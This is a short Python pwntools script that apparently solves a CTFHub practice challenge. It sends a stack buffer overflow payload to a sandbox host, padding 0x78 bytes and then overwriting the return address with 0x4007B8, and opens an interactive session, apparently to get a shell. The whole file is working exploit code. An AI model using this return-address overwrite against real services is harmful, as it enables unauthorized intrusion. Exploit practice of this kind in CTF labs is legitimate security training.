from pwn import *
context(log_level = 'debug')

payload = b'a' * (0x70 + 0x8) + p64(0x4007B8)

q = remote("challenge-ed7237ca41fb3ddf.sandbox.ctfhub.com", 23623)


q.sendline(payload)
q.interactive()

